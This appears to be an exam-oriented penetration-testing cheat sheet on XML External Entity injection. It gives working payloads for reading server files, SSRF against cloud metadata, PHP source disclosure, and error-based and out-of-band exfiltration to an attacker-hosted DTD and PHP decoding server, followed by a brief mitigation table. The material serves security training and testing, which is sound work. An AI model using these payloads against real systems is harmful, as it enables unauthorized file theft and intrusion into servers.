# 13 — XML External Entity (XXE) Injection
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WEB_HUB]]

> [!TLDR]
> **WHEN:** Application accepts and processes XML input (e.g., APIs, SOAP, SVG uploads, contact forms).
>
> **FLOW:** IDENTIFY XML → TEST BASIC ENTITY → EXPLOIT (File Read / SSRF) → IF BLIND: ERROR-BASED OR OOB EXFILTRATION
>
> **PRIMARY CHECKS:** `<!DOCTYPE`, `&entity;`, `php://filter`, `XXEinjector`, Burp Intruder
>
> **GOAL:** Read sensitive server files, achieve Remote Code Execution (RCE), or perform Server-Side Request Forgery (SSRF) by abusing weakly configured XML parsers.

---

## 🎯 OBJECTIVE

Exploit the XML parser's ability to resolve external entities. By injecting malicious Document Type Definitions (DTDs), force the server to read local files, make internal network requests, or leak data out-of-band (OOB) when the application is blind to the output.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# XXEinjector (Automated OOB Exfiltration)
ruby XXEinjector.rb --host=172.16.5.200 --httpport=8000 --file=/tmp/xxe.req --path=/etc/passwd --oob=http --phpfilter

# Custom Bash Tester
curl -s -X POST "$URL" -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><!DOCTYPE test [<!ENTITY xxe "XXE_TEST">]><root>&xxe;</root>' | grep -i "XXE_TEST"
```

## Manual

### XML Input Detection
Look for endpoints accepting:
- `Content-Type: application/xml` or `text/xml`
- SOAP envelopes (`application/soap+xml`)
- SVG file uploads (`image/svg+xml`)
- Sitemap or RSS feed processors

### Basic Entity Test
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY test "XXE_INJECTION_SUCCESS">
]>
<root>
    <email>&test;</email>
</root>
```

> [!CHECK]  
> **Vulnerability Indicators:**
> - The response reflects `XXE_INJECTION_SUCCESS`.
> - Non-vulnerable apps render the raw string `&test;`.
> - XML parsing errors reveal the parser type/version (e.g., `libxml`, `Java SAX`).

---

# 🧭 02 — DECISION TREE

```text
                     XML INPUT IDENTIFIED
                          │
                          ▼
                 Test Basic Entity (&test;)
                          │
                          ▼
                 Value Reflected in Response?
                    │           │
                   YES          NO (Blind XXE)
                    │           │
                    ▼           ▼
              Basic File Read  Does app return XML Errors?
              (file:///etc/passwd)  │
                    │              YES          NO
                    ▼               │            │
              Need Source Code?     ▼            ▼
                    │         Error-Based   OOB Exfiltration
                   YES            │            │
                    ▼             ▼            ▼
              php://filter   Force URI Error  HTTP/DNS Callback
              (base64)       (%nonExistent)   with %file; payload
                    │
                    ▼
              Decode & Analyze
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Basic File Disclosure & SSRF

> [!WHEN]  
> The application reflects the parsed entity value in the HTTP response.

### EXPLOIT (File Read)
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY file SYSTEM "file:///etc/passwd">
]>
<root>
    <email>&file;</email>
</root>
```

### EXPLOIT (SSRF)
```xml
<!DOCTYPE root [
  <!ENTITY ssrf SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root>
    <email>&ssrf;</email>
</root>
```

---

## Attack Vector 2 — Source Code Disclosure (PHP Filter)

> [!WHEN]  
> Reading a `.php` file directly breaks the XML structure (due to `<` and `>` characters).

### EXPLOIT
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY source SYSTEM "php://filter/convert.base64-encode/resource=index.php">
]>
<root>
    <email>&source;</email>
</root>
```

### VERIFY
```bash
# Extract the base64 string from the response and decode
echo "PD9waHAgZWNobyAiSGVsbG8iOyA/Pg==" | base64 -d
```

---

## Attack Vector 3 — Error-Based Exfiltration

> [!WHEN]  
> The application is blind (no reflection), but returns detailed XML parsing errors.

### EXPLOIT
**Step 1: Host `xxe.dtd` on attacker machine**
```xml
<!-- xxe.dtd -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % error "<!ENTITY content SYSTEM '%nonExistingEntity;/%file;'>">
```

**Step 2: Send Payload**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY % remote SYSTEM "http://172.16.5.200:8000/xxe.dtd">
  %remote;
  %error;
]>
<root>
    <email>test@example.com</email>
</root>
```

### VERIFY
The server attempts to resolve `%nonExistingEntity;/root:x:0:0...`, fails, and returns an error message containing the file contents:  
`Error: Invalid URI: 'nonExistingEntity/root:x:0:0:root:/root:/bin/bash...'`

---

## Attack Vector 4 — Out-of-Band (OOB) Data Exfiltration

> [!WHEN]  
> Completely blind: no reflection AND no detailed error messages.

### EXPLOIT
**Step 1: Host `xxe.dtd` on attacker machine**
```xml
<!-- xxe.dtd -->
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % oob "<!ENTITY content SYSTEM 'http://172.16.5.200:8000/?exfil=%file;'>">
```

**Step 2: Start Decoding Server**
```php
<?php
// index.php on attacker machine
if(isset($_GET['exfil'])){
    error_log(base64_decode($_GET['exfil']));
}
?>
```
```bash
php -S 0.0.0.0:8000
```

**Step 3: Send Payload**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY % remote SYSTEM "http://172.16.5.200:8000/xxe.dtd">
  %remote;
  %oob;
]>
<root>&content;</root>
```

### VERIFY
Check the PHP server logs (`php -S` output or `error_log`) for the decoded file contents.

---

## Attack Vector 5 — CDATA Bypass (Advanced)

> [!WHEN]  
> Target file contains characters that break XML parsing, and error-based is not viable.

### EXPLOIT
**Step 1: Host `xxe.dtd`**
```xml
<!ENTITY % begin "<![CDATA[">
<!ENTITY % file SYSTEM "file:///var/www/html/config.php">
<!ENTITY % end "]]>">
<!ENTITY % joined "%begin;%file;%end;">
```

**Step 2: Send Payload**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY % remote SYSTEM "http://172.16.5.200:8000/xxe.dtd">
  %remote;
]>
<root>
    <email>&joined;</email>
</root>
```
*Note: This cleanly wraps the file content in CDATA, preventing XML parsing errors.*

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# Verify File Read
curl -s -X POST "$URL" -d '<!DOCTYPE...>' | grep -q "root:x:0:0" && echo "LFI SUCCESS"

# Verify OOB Hit
tail -f /var/log/php_errors.log | grep "XXE Data"
```

> [!SUCCESS]  
> Sensitive data is successfully extracted, or the attacker server logs confirm the OOB callback with the payload.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> XXE is primarily a read/exfiltration vulnerability. Cleanup is minimal but requires removing any uploaded malicious DTDs or web shells if RCE was achieved.

### Action
- Stop the attacker-side PHP/Python HTTP server.
- Remove any `shell.php` files uploaded via `expect://` or similar RCE vectors.

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
XXE EXPLOITATION
│
├── Identify XML Input (API, SOAP, SVG)
├── Test Basic Entity (<!ENTITY test "XXE">)
│      └── Reflected? → YES: file:///etc/passwd or php://filter
│      └── Reflected? → NO: Blind XXE
│
├── Blind XXE Branch:
│      ├── Errors visible? → YES: Error-Based Exfiltration (%nonExisting;/%file;)
│      └── Errors visible? → NO: OOB Exfiltration (HTTP/DNS callback with %file;)
│
└── Advanced: CDATA wrapping for binary/special char files
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Payload / Command |
|---|---|
| Basic Entity Test | `<!DOCTYPE root [<!ENTITY xxe "TEST">]><root>&xxe;</root>` |
| File Read | `<!ENTITY file SYSTEM "file:///etc/passwd">` |
| PHP Source Read | `<!ENTITY src SYSTEM "php://filter/convert.base64-encode/resource=index.php">` |
| SSRF | `<!ENTITY ssrf SYSTEM "http://internal-api.local/admin">` |
| Error-Based DTD | `<!ENTITY % err "<!ENTITY x SYSTEM '%fake;/%file;'>">` |
| OOB DTD | `<!ENTITY % oob "<!ENTITY x SYSTEM 'http://ATTACKER_IP/?d=%file;'>">` |
| Decode Base64 | `echo "<BASE64>" \| base64 -d` |
| XXEinjector | `ruby XXEinjector.rb --host=IP --file=req.txt --path=/etc/passwd --oob=http --phpfilter` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Basic XXE | WAF rules matching `<!ENTITY` or `SYSTEM` | Disable DTD processing entirely (`disallow-doctype-decl`) |
| PHP Filter Abuse | Base64 strings in XML responses | Disable `allow_url_include`; sanitize XML output |
| OOB Exfiltration | Outbound HTTP/DNS requests to unknown IPs | Egress filtering; block outbound connections from web servers |
| Billion Laughs (DoS) | Exponential entity expansion in parser | Limit XML entity expansion depth/size in parser config |

**Secure PHP Configuration:**
```php
libxml_disable_entity_loader(true);
$doc = new DOMDocument();
$doc->resolveExternals = false;
$doc->substituteEntities = false;
```

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **XXE is a Swiss Army Knife.** It is not just a file-reading bug; it is a gateway to SSRF, RCE (via `expect://` or web shell drops), and Denial of Service. When the application is blind, do not give up: **Error-based** and **Out-of-Band (OOB)** exfiltration are highly reliable fallbacks that turn a "no impact" finding into a critical breach.

> [!TLDR]  
> **1. Find XML → 2. Test Entity → 3. If reflected: File/SSRF → 4. If blind: Error-Based or OOB → 5. Decode/Analyze.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WEB_HUB]]  ·  Manual home → [[README]]

